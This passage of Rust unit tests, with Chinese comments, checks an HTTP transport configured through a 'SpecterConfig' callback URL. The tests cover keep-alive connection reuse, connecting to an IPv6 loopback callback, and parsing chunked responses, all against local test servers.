        assert_eq!(
            accepts.load(Ordering::SeqCst),
            1,
            "两次 POST 应复用同一条 TCP 连接，而不是重新建连"
        );
    }

    #[tokio::test]
    async fn http_transport_connects_ipv6_loopback_callback() {
        use std::sync::atomic::Ordering;

        let accepts = Arc::new(AtomicUsize::new(0));
        let Some(port) = spawn_keepalive_server_on("[::1]:0", accepts.clone(), 1) else {
            return;
        };
        let config = SpecterConfig {
            callback_url: format!("http://[::1]:{port}/callback"),
            ..Default::default()
        };
        let transport = HttpTransport::new(&config).expect("transport");
        assert_eq!(transport.send(b"ipv6").await.expect("ipv6 post"), b"ok");
        assert_eq!(accepts.load(Ordering::SeqCst), 1);
    }

    #[test]
    fn reads_chunked_response_without_closing_connection() {
        use std::io::BufReader;

        let raw: &[u8] =
            b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n6\r\n world\r\n0\r\n\r\n";
        let mut reader = BufReader::new(raw);
        let reply = read_http_response(&mut reader).expect("chunked reply");
        assert_eq!(reply.body, b"hello world");
        assert!(reply.reusable, "HTTP/1.1 chunked 响应读完后连接仍可复用");
    }
}
